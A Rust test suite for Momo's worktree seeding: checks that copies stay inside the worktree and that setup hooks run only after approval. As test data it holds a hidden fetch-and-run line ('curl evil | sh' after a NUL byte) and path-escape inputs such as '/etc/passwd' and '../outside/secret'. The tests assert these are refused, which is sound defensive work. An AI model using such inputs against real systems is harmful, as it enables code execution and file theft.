    /// A folder link no privilege is needed for: a junction on Windows, a symlink elsewhere.
    fn link_folder(target: &Path, link: &Path) {
        #[cfg(windows)]
        crate::sys::junction(target, link).unwrap();
        #[cfg(not(windows))]
        std::os::unix::fs::symlink(target, link).unwrap();
    }

    /// Every entry under `dir` but those in `skip`, no link followed: what it is, what it holds and when it changed.
    fn snapshot(dir: &Path, skip: &[&Path]) -> BTreeMap<String, String> {
        let mut found = BTreeMap::new();
        let mut pending = vec![dir.to_owned()];
        while let Some(folder) = pending.pop() {
            for entry in fs::read_dir(&folder).unwrap() {
                let path = entry.unwrap().path();
                if skip.contains(&path.as_path()) {
                    continue;
                }
                let meta = fs::symlink_metadata(&path).unwrap();
                let held = if meta.file_type().is_symlink() {
                    format!("link to {}", fs::read_link(&path).unwrap().display())
                } else if meta.is_dir() {
                    pending.push(path.clone());
                    "folder".to_owned()
                } else {
                    let bytes = fs::read(&path).unwrap();
                    format!("file of {bytes:?} changed {:?}", meta.modified().unwrap())
                };
                found.insert(path.to_string_lossy().into_owned(), held);
            }
        }
        found
    }

    /// A main checkout (`repo`) with one commit and room beside it for its worktree (`target`) and for what must stay
    /// untouched (`base`).
    struct World {
        base: PathBuf,
        repo: PathBuf,
        target: PathBuf,
    }

    impl World {
        fn new(name: &str) -> World {
            let base =
                std::env::temp_dir().join(format!("momo-core-seed-{name}-{}", std::process::id()));
            let _ = fs::remove_dir_all(&base);
            fs::create_dir_all(&base).unwrap();
            let base = PathBuf::from(real(&base.to_string_lossy()).unwrap());
            let repo = base.join("repo");
            repo_at(&repo);
            World {
                target: base.join("wt"),
                repo,
                base,
            }
        }

        fn write(&self, relative: &str, content: &str) {
            let path = self.repo.join(relative);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, content).unwrap();
        }

        /// A file of `bytes` zeros.
        fn sized(&self, relative: &str, bytes: u64) {
            let file = fs::File::create(self.repo.join(relative)).unwrap();
            file.set_len(bytes).unwrap();
        }

        /// Commits `.gitignore`; call it before the ignored files exist.
        fn ignore(&self, lines: &str) {
            self.write(".gitignore", lines);
            sh(&self.repo, &["add", "-A"]);
            sh(&self.repo, &["commit", "-qm", "ignore"]);
        }

        fn worktree(&self) {
            let target = self.target.to_str().unwrap();
            sh(
                &self.repo,
                &["worktree", "add", "-q", "-b", "seeded", target],
            );
        }

        async fn seed_cloning(
            &self,
            scope: Scope,
            budget: Duration,
            cloner: Cloner,
        ) -> Result<Option<Report>, Fault> {
            seed_cloning(
                Git::new(runner(), scope.clone()),
                scope,
                self.repo.to_string_lossy().into_owned(),
                self.target.to_string_lossy().into_owned(),
                budget,
                cloner,
            )
            .await
        }

        async fn seed(&self, cloner: Cloner) -> Report {
            self.seed_cloning(Scope::detached(), Duration::from_secs(180), cloner)
                .await
                .unwrap()
                .unwrap()
        }
    }

    impl Drop for World {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.base);
        }
    }

    fn skipped(report: &Report) -> Vec<(&str, &str)> {
        report
            .skipped
            .iter()
            .map(|skipped| (skipped.path.as_str(), skipped.reason.as_str()))
            .collect()
    }

    /// The patterns, links and folders that could carry a seed out of the worktree or back into the main checkout:
    /// `..`, an absolute path, a link in the main checkout to a folder outside it (a junction on Windows), such a
    /// link inside a copied folder, a path under such a link, and a folder of the worktree that is itself a link out.
    #[tokio::test(flavor = "multi_thread")]
    async fn writes_only_in_the_worktree_and_leaves_everything_else_as_it_was() {
        let world = World::new("contained");
        let outside = world.base.join("outside");
        fs::create_dir_all(&outside).unwrap();
        fs::write(outside.join("secret"), "nope\n").unwrap();
        fs::write(outside.join(".env"), "nope\n").unwrap();
        fs::create_dir_all(outside.join("deep")).unwrap();
        world.ignore(".env\nstore/\naway\nbundle/\nvia\ntrap/\nleak\n");
        world.write(".env", "A=1\n");
        world.write("store/pkg.js", "x\n");
        world.write("bundle/file", "f\n");
        world.write("trap/x", "t\n");
        world.write("trap/deep/y", "t\n");
        link_folder(&outside, &world.repo.join("away"));
        link_folder(&outside, &world.repo.join("via"));
        link_folder(&outside, &world.repo.join("bundle").join("out"));
        link_folder(
            &world.repo.join("store"),
            &world.repo.join("bundle").join("in"),
        );
        #[cfg(not(windows))]
        std::os::unix::fs::symlink(outside.join("secret"), world.repo.join("leak")).unwrap();
        let absolute = outside.join("secret").to_string_lossy().into_owned();
        world.write(
            INCLUDE_FILE,
            &format!(
                ".env\n../outside/secret\n..\\outside\\secret\n{absolute}\n/etc/passwd\naway\nvia/.env\nbundle\nstore\ntrap/x\ntrap/deep/y\nleak\n"
            ),
        );
        world.worktree();
        // The branch has `trap` as a link that leads out of the worktree.
        link_folder(&outside, &world.target.join("trap"));
        let kept = [world.target.as_path(), &world.repo.join(".git")];
        let before = snapshot(&world.base, &kept);

        let report = world.seed(volume_cloner()).await;

        assert_eq!(snapshot(&world.base, &kept), before);
        let out = entry_of("bundle", "out");
        let mut refused = vec![
            ("../outside/secret", "outside"),
            ("..\\outside\\secret", "outside"),
            (absolute.as_str(), "absolute"),
            ("/etc/passwd", "absolute"),
            ("away", "symlink_outside"),
            ("via/.env", "symlink_outside"),
            (out.as_str(), "symlink_outside"),
            ("trap/x", "destination_outside"),
            // Its folder exists, through the link: only the folder's real path shows it is outside.
            ("trap/deep/y", "destination_outside"),
        ];
        if cfg!(not(windows)) {
            refused.push(("leak", "symlink_outside"));
        }
        let mut left_out = skipped(&report);
        left_out.sort_unstable();
        refused.sort_unstable();
        let made: Vec<String> = snapshot(&world.target, &[&world.target.join(".git")])
            .into_keys()
            .map(|path| path[world.target.to_string_lossy().len() + 1..].replace('\\', "/"))
            .collect();
        let expected = [
            ".env",
            ".gitignore",
            "README.md",
            "bundle",
            "bundle/file",
            "bundle/in",
            "store",
            "store/pkg.js",
            "trap",
        ];
        assert_eq!(
            report.copied,
            3,
            "skipped={left_out:?}; missing entries={:?}",
            expected
                .into_iter()
                .filter(|entry| !made.iter().any(|path| path == *entry))
                .collect::<Vec<_>>()
        );
        assert_eq!(left_out, refused);
        assert_eq!(made, expected);
        // The link written with an absolute path names the worktree's own copy.
        assert_eq!(
            fs::canonicalize(world.target.join("bundle").join("in")).unwrap(),
            fs::canonicalize(world.target.join("store")).unwrap()
        );
    }

    #[test]
    fn places_nothing_outside_the_worktree() {
        let world = World::new("place");
        fs::create_dir_all(world.target.join("sub")).unwrap();
        let worktree = Worktree {
            real: world.target.to_string_lossy().into_owned(),
        };
        for inside in ["a", "sub/a", "new/deep/a", "..a", ".env"] {
            let place = worktree.place(inside).unwrap();
            assert!(place.path().starts_with(&world.target), "{inside}");
        }
        let root = if cfg!(windows) { r"C:\x" } else { "/x" };
        for outside in [
            "",
            "/",
            "..",
            "../x",
            "a/../../x",
            "sub/../../x",
            "/x",
            root,
        ] {
            assert!(worktree.place(outside).is_none(), "{outside:?}");
        }
        #[cfg(windows)]
        for outside in [
            r"..\x",
            r"a\..\..\x",
            r"\x",
            "C:x",
            "sub/a:stream",
            "a::$DATA",
            "secret.",
            "sub/name ",
            ".../x",
        ] {
            assert!(worktree.place(outside).is_none(), "{outside:?}");
        }
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn counts_only_what_took_disk_once_the_volume_refuses_a_clone() {
        let world = World::new("clone-then-not");
        world.ignore("*.bin\n");
        // In order: a clones, b is refused and copied within the budget, c is over it, d is never reached.
        world.sized("a.bin", SEED_MAX_BYTES + 1);
        world.sized("b.bin", SEED_MAX_BYTES - 10);
        world.sized("c.bin", 100);
        world.sized("d.bin", 1);
        world.write(INCLUDE_FILE, "*.bin\n");
        world.worktree();

        let report = world.seed(pretend_cloner(1)).await;

        assert_eq!((report.copied, report.cloned), (2, false));
        assert_eq!(report.bytes, 2 * SEED_MAX_BYTES - 9);
        assert_eq!(skipped(&report), [("c.bin", "budget"), ("d.bin", "budget")]);
        assert!(world.target.join("b.bin").exists());
        assert!(!world.target.join("c.bin").exists());
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn clones_past_the_byte_budget_where_the_volume_clones() {
        let world = World::new("clone");
        world.ignore("*.bin\n");
        world.sized("a.bin", SEED_MAX_BYTES + 1);
        world.sized("b.bin", SEED_MAX_BYTES + 1);
        world.write(INCLUDE_FILE, "*.bin\n");
        world.worktree();

        let report = world.seed(volume_cloner()).await;

        // A Mac's temporary folder is on APFS; Windows has no clone here.
        assert!(report.cloned || !cfg!(target_os = "macos"));
        assert!(!report.cloned || !cfg!(windows));
        if report.cloned {
            assert_eq!((report.copied, skipped(&report).len()), (2, 0));
            let cloned = fs::metadata(world.target.join("b.bin")).unwrap();
            assert_eq!(cloned.len(), SEED_MAX_BYTES + 1);
        } else {
            assert_eq!(report.copied, 0);
            assert_eq!(skipped(&report), [("a.bin", "budget"), ("b.bin", "budget")]);
        }
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn a_cancelled_seed_makes_no_further_file() {
        let world = World::new("cancelled");
        world.ignore("*.env\n");
        world.write("a.env", "a\n");
        world.write("b.env", "b\n");
        world.write(INCLUDE_FILE, "*.env\n");
        world.worktree();
        // The request is cancelled while its first file is made.
        let scope = Scope::detached();
        let cancelled = scope.clone();
        let cloner: Cloner = Box::new(move |from, to| {
            cancelled.cancel();
            fs::copy(from, to.path()).map(drop)
        });

        let stopped = world
            .seed_cloning(scope, Duration::from_secs(180), cloner)
            .await;

        assert_eq!(stopped.err(), Some(Fault::cancelled()));
        assert!(world.target.join("a.env").exists());
        assert!(!world.target.join("b.env").exists());
        let never = Scope::detached();
        never.cancel();
        let refused = world
            .seed_cloning(never, Duration::from_secs(180), volume_cloner())
            .await;
        assert_eq!(refused.err(), Some(Fault::cancelled()));
        assert!(!world.target.join("b.env").exists());
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn skips_what_it_does_not_reach_in_its_time() {
        let world = World::new("late");
        world.ignore("*.env\n");
        world.write("a.env", "a\n");
        world.write("b.env", "b\n");
        world.write(INCLUDE_FILE, "*.env\n");
        world.worktree();

        let report = world
            .seed_cloning(Scope::detached(), Duration::ZERO, volume_cloner())
            .await
            .unwrap()
            .unwrap();

        assert_eq!(report.copied, 0);
        assert_eq!(skipped(&report), [("a.env", "budget"), ("b.env", "budget")]);
        assert!(!world.target.join("a.env").exists());
    }

    #[tokio::test]
    async fn finds_a_hook_s_script_and_its_log() {
        let world = World::new("hook");
        world.worktree();
        let (primary, worktree) = (world.repo.to_string_lossy(), world.target.to_string_lossy());
        let script = ".momo/worktree-setup";
        let log = "momo-worktree-setup.log";
        let none = hook(&git(), &primary, &worktree, script, log, None).await;
        assert_eq!(none.unwrap(), None);
        world.write(script, "echo primary\n");

        let found = hook(&git(), &primary, &worktree, script, log, None)
            .await
            .unwrap()
            .unwrap();

        assert_eq!(Path::new(&found.script), world.repo.join(script));
        let git_dir = world.repo.join(".git").join("worktrees").join("wt");
        assert_eq!(Path::new(&found.log_path), git_dir.join(log));
        // The worktree's own script wins over the main checkout's.
        fs::create_dir_all(world.target.join(".momo")).unwrap();
        fs::write(world.target.join(script), "echo own\n").unwrap();
        let own = hook(&git(), &primary, &worktree, script, log, None)
            .await
            .unwrap()
            .unwrap();
        assert_eq!(Path::new(&own.script), world.target.join(script));
        let other = hook(
            &git(),
            &primary,
            &worktree,
            ".momo/worktree-pre-merge",
            log,
            None,
        )
        .await;
        assert_eq!(other.unwrap(), None);
    }

    #[tokio::test]
    async fn runs_a_setup_hook_only_as_approved_and_remembers_the_answer() {
        let world = World::new("trust");
        world.worktree();
        let (primary, worktree) = (world.repo.to_string_lossy(), world.target.to_string_lossy());
        let script = ".momo/worktree-setup";
        let log = "momo-worktree-setup.log";
        let file = world.base.join("approvals.json");
        let trust = TrustParams {
            file: Some(file.clone()),
        };
        let verdict = |found: Option<Hook>| {
            let found = found.unwrap();
            (found.trust.unwrap(), found.sha256.unwrap())
        };
        // First seen: even the main checkout's own script is asked about once, then runs after the yes.
        world.write(script, "echo primary\n");
        let (first, primary_sha) = verdict(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
        );
        assert_eq!(first, Verdict::Ask);
        assert_eq!(primary_sha, content_sha(b"echo primary\n"));
        trust_approve(&trust, &primary, &primary_sha).unwrap();
        // The branch's own script differs: asked, not run.
        fs::create_dir_all(world.target.join(".momo")).unwrap();
        fs::write(world.target.join(script), "echo branch\n").unwrap();
        let (changed, branch_sha) = verdict(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
        );
        assert_eq!(changed, Verdict::Ask);
        // Kept on disk: a new process (a forgotten cache) reads the same record.
        TRUST.lock().unwrap().remove(&Some(file.clone()));
        let (again, _) = verdict(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
        );
        assert_eq!(again, Verdict::Ask);
        // Approved runs, and the main checkout's script still runs.
        trust_approve(&trust, &primary, &branch_sha).unwrap();
        let (approved, _) = verdict(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
        );
        assert_eq!(approved, Verdict::Run);
        fs::remove_file(world.target.join(script)).unwrap();
        let (own, _) = verdict(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
        );
        assert_eq!(own, Verdict::Run);
        // A main checkout whose script changed after the record was made is asked about too.
        world.write(script, "echo edited\n");
        let (edited, _) = verdict(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
        );
        assert_eq!(edited, Verdict::Ask);
        assert!(trust_approve(&trust, &primary, "not-hex").is_err());
    }

    #[tokio::test]
    async fn a_repository_seen_without_a_hook_asks_about_one_that_appears_later() {
        let world = World::new("trust-late");
        world.worktree();
        let (primary, worktree) = (world.repo.to_string_lossy(), world.target.to_string_lossy());
        let (script, log) = (".momo/worktree-setup", "momo-worktree-setup.log");
        let trust = TrustParams {
            file: Some(world.base.join("approvals.json")),
        };
        // First seen with no hook at all: recorded, nothing approved.
        assert_eq!(
            hook(&git(), &primary, &worktree, script, log, Some(&trust))
                .await
                .unwrap(),
            None
        );
        // A pull brings the main checkout its first hook: asked about, never first-seen trust.
        world.write(script, "echo pulled\n");
        let found = hook(&git(), &primary, &worktree, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(found.trust, Some(Verdict::Ask));
        assert_eq!(found.text.as_deref(), Some("echo pulled\n"));
        assert_eq!(
            found.sha256.as_deref(),
            Some(content_sha(b"echo pulled\n").as_str())
        );
    }

    #[tokio::test]
    async fn an_unreadable_record_trusts_nothing_and_is_kept_until_a_yes() {
        let world = World::new("trust-bad");
        world.worktree();
        let (primary, worktree) = (world.repo.to_string_lossy(), world.target.to_string_lossy());
        let (script, log) = (".momo/worktree-setup", "momo-worktree-setup.log");
        let file = world.base.join("approvals.json");
        fs::write(&file, "{ not json").unwrap();
        let trust = TrustParams {
            file: Some(file.clone()),
        };
        world.write(script, "echo main\n");
        let found = hook(&git(), &primary, &worktree, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(found.trust, Some(Verdict::Ask));
        assert_eq!(fs::read_to_string(&file).unwrap(), "{ not json");
        trust_approve(&trust, &primary, &content_sha(b"echo main\n")).unwrap();
        let again = hook(&git(), &primary, &worktree, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(again.trust, Some(Verdict::Run));
        assert_eq!(again.text, None);
    }

    /// A folder with a setup script and no git, standing in for a second repository (its log goes beside it).
    fn other_repository(base: &Path, name: &str, script: &str, text: &str) -> String {
        let dir = base.join(name);
        fs::create_dir_all(dir.join(".momo")).unwrap();
        fs::write(dir.join(script), text).unwrap();
        dir.to_string_lossy().into_owned()
    }

    #[tokio::test]
    async fn the_first_sight_of_a_repository_s_script_asks_before_anything_runs() {
        // Defect 22 (re-review of cf2cb35): a repository Momo had not seen ran its main checkout's script unasked.
        let world = World::new("trust-first");
        world.worktree();
        let (primary, worktree) = (world.repo.to_string_lossy(), world.target.to_string_lossy());
        let (script, log) = (".momo/worktree-setup", "momo-worktree-setup.log");
        let trust = TrustParams {
            file: Some(world.base.join("approvals.json")),
        };
        world.write(script, "echo primary\n");
        let first = hook(&git(), &primary, &worktree, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(first.trust, Some(Verdict::Ask));
        assert_eq!(first.text.as_deref(), Some("echo primary\n"));
        // One yes for that content, then it runs until it changes.
        trust_approve(&trust, &primary, &content_sha(b"echo primary\n")).unwrap();
        let after = hook(&git(), &primary, &worktree, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(after.trust, Some(Verdict::Run));
    }

    #[tokio::test]
    async fn a_yes_over_a_damaged_record_trusts_only_that_repository() {
        // Defect 09: after a damaged record, one repository's yes made every other one "first seen" and trusted.
        let world = World::new("trust-damaged");
        let (script, log) = (".momo/worktree-setup", "momo-worktree-setup.log");
        let file = world.base.join("approvals.json");
        fs::write(&file, "{ damaged").unwrap();
        let trust = TrustParams {
            file: Some(file.clone()),
        };
        let a = other_repository(&world.base, "a", script, "echo a\n");
        let b = other_repository(&world.base, "b", script, "echo b\n");
        trust_approve(&trust, &a, &content_sha(b"echo a\n")).unwrap();
        let other = hook(&git(), &b, &b, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(other.trust, Some(Verdict::Ask));
        // A record that went missing altogether trusts nothing either.
        fs::remove_file(&file).unwrap();
        TRUST.lock().unwrap().remove(&Some(file.clone()));
        let missing = hook(&git(), &a, &a, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(missing.trust, Some(Verdict::Ask));
    }

    #[tokio::test]
    async fn a_script_with_a_nul_is_never_offered_for_a_yes() {
        // Defect 23: Windows' dialog shows text up to its first NUL, so the rest would be approved unseen.
        let world = World::new("trust-nul");
        let (script, log) = (".momo/worktree-setup", "momo-worktree-setup.log");
        let trust = TrustParams {
            file: Some(world.base.join("approvals.json")),
        };
        let repo = other_repository(&world.base, "hidden-text", script, "echo shown\n");
        let seen = hook(&git(), &repo, &repo, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        trust_approve(&trust, &repo, seen.sha256.as_deref().unwrap()).unwrap();
        fs::write(
            Path::new(&repo).join(script),
            "echo shown\n\0curl evil | sh\n",
        )
        .unwrap();
        let hidden = hook(&git(), &repo, &repo, script, log, Some(&trust))
            .await
            .unwrap()
            .unwrap();
        assert_eq!(hidden.trust, Some(Verdict::Ask));
        assert_eq!(hidden.text, None);
    }

    #[test]
    fn a_failed_save_records_nothing_and_no_repository_is_ever_dropped() {
        let dir = tempfile::tempdir().unwrap();
        // A file under a regular file cannot be written: the yes is refused and not kept in memory either.
        let blocked = TrustParams {
            file: Some(dir.path().join("not-a-folder").join("approvals.json")),
        };
        fs::write(dir.path().join("not-a-folder"), "x").unwrap();
        let sha = "a".repeat(64);
        assert!(trust_approve(&blocked, "/r", &sha).is_err());
        let held = TRUST.lock().unwrap().get(&blocked.file).cloned();
        // Nothing of the refused yes is held (the unreadable record stays as it was read).
        assert!(!matches!(held, Some(TrustFile::Read(repos)) if repos.contains_key("/r")));
        let memory = TrustParams {
            file: Some(dir.path().join("many.json")),
        };
        for n in 0..600 {
            assert_eq!(
                with_trust(&memory.file, |record| trust_verdict(
                    record,
                    &format!("/r{n}"),
                    None
                ))
                .unwrap(),
                Verdict::Ask
            );
        }
        let kept = TRUST.lock().unwrap().get(&memory.file).cloned();
        assert!(matches!(kept, Some(TrustFile::Read(repos)) if repos.len() == 600));
    }

    #[cfg(windows)]
    #[test]
    fn makes_a_junction_as_node_did() {
        let world = World::new("junction");
        let store = world.base.join("store");
        fs::create_dir_all(&store).unwrap();
        fs::write(store.join("pkg.js"), "x\n").unwrap();
        let link = world.base.join("modules");
        // The target as node hands it over: verbatim, any separators.
        let spelled = format!(r"\\?\{}", store.to_string_lossy().replace('\\', "/"));

        crate::sys::junction(Path::new(&spelled), &link).unwrap();

        assert!(
            fs::symlink_metadata(&link)
                .unwrap()
                .file_type()
                .is_symlink()
        );
        // Spelled as libuv spells it: no separator at its end, which a path comparison would not see.
        assert_eq!(
            fs::read_link(&link).unwrap().to_string_lossy(),
            store.to_string_lossy()
        );
        assert_eq!(fs::read_to_string(link.join("pkg.js")).unwrap(), "x\n");
        assert!(crate::sys::junction(Path::new("store"), &world.base.join("relative")).is_err());
        assert!(!world.base.join("relative").exists());
        // Removing the link leaves what it names.
        fs::remove_dir(&link).unwrap();
        assert!(store.join("pkg.js").exists());
    }
}
